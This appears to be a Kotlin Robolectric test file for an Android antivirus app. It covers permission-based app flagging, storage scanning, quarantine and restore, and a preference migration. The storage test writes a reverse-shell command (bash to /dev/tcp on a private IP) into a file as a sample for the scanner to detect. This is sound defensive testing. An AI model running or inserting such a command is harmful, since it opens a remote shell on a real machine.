package dev.bloodstone.av

import android.content.pm.ApplicationInfo
import android.content.pm.PackageInfo
import androidx.test.core.app.ApplicationProvider
import dev.bloodstone.av.data.Level
import dev.bloodstone.av.data.ScanStore
import dev.bloodstone.av.scan.DeviceScanner
import dev.bloodstone.av.scan.ScanWorker
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.Shadows.shadowOf
import org.robolectric.annotation.Config

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [35])
class DeviceScannerTest {
    private val ctx = ApplicationProvider.getApplicationContext<android.app.Application>()

    private fun install(pkg: String, label: String, vararg perms: String, system: Boolean = false) {
        val ai = ApplicationInfo().apply {
            packageName = pkg
            nonLocalizedLabel = label
            flags = if (system) ApplicationInfo.FLAG_SYSTEM else 0
            sourceDir = "/nonexistent/$pkg.apk"
        }
        shadowOf(ctx.packageManager).installPackage(PackageInfo().apply {
            packageName = pkg
            applicationInfo = ai
            requestedPermissions = arrayOf(*perms)
        })
    }

    @Test fun flagsRiskyAppsOnly() {
        install("com.example.notes", "Notes", "android.permission.INTERNET")
        install("com.example.flashlight", "Flashlight Pro",
            "android.permission.READ_SMS", "android.permission.BIND_ACCESSIBILITY_SERVICE", "android.permission.SYSTEM_ALERT_WINDOW")
        install("com.android.phone", "Phone", "android.permission.READ_SMS", "android.permission.SEND_SMS", system = true)

        val result = DeviceScanner(ctx).scanAll(scheduled = false)
        assertTrue(result.appsChecked >= 3)
        assertEquals(listOf("com.example.flashlight"), result.apps.map { it.packageName })
        assertEquals(Level.THREAT, result.apps.single().level)
        assertEquals(0, result.filesChecked) // no folder chosen

        // What the worker persists is what the UI shows.
        val store = ScanStore(ScanWorker.storeFile(ctx))
        store.save(result)
        assertEquals(result, store.load())
    }

    @Test fun scansStorageAsFilesAndQuarantinesAndRestores() {
        val root = java.io.File(ctx.cacheDir, "storage").apply { deleteRecursively(); mkdirs() }
        java.io.File(root, "Download").mkdirs()
        java.io.File(root, "Download/notes.txt").writeText("hello")
        val bad = java.io.File(root, "Download/x.sh").apply { writeText("#!/bin/sh\nbash -i >& /dev/" + "tcp/10.0.0.1/4444 0>&1\n") }
        // Other apps' private data is not shared storage and is skipped.
        java.io.File(root, "Android/data/com.other").mkdirs()
        java.io.File(root, "Android/data/com.other/y.sh").writeText(bad.readText())

        val s = DeviceScanner(ctx)
        val (count, found) = s.scanStorage(root, {})
        assertEquals(2, count)
        val item = found.single()
        assertEquals("x.sh", item.name)
        assertEquals(Level.THREAT, item.level)

        val moved = s.quarantine(item)!!
        assertTrue(!bad.exists())
        java.io.File(root, "Download/x.sh").writeText("a new file with the same name")
        assertEquals("x.sh", s.restore(moved.quarantinedId!!).getOrThrow())
        // The restored copy doesn't overwrite the newer file.
        assertTrue(java.io.File(root, "Download/x (1).sh").readText().contains("bash -i"))
        assertEquals("a new file with the same name", java.io.File(root, "Download/x.sh").readText())
    }

    @Test fun foldersPreferenceMigratesOldSingleFolder() {
        val sp = ctx.getSharedPreferences("bloodstone", android.content.Context.MODE_PRIVATE)
        sp.edit().clear().putString("folder", "content://tree/a").putString("folder_name", "Download").commit()
        val prefs = dev.bloodstone.av.data.Prefs(ctx)
        assertEquals(listOf("Download"), prefs.folders.map { it.name })
        prefs.folders = prefs.folders + dev.bloodstone.av.data.Folder(android.net.Uri.parse("content://tree/b"), "DCIM")
        assertEquals(listOf("Download", "DCIM"), dev.bloodstone.av.data.Prefs(ctx).folders.map { it.name })
        assertTrue(!sp.contains("folder"))
    }
}
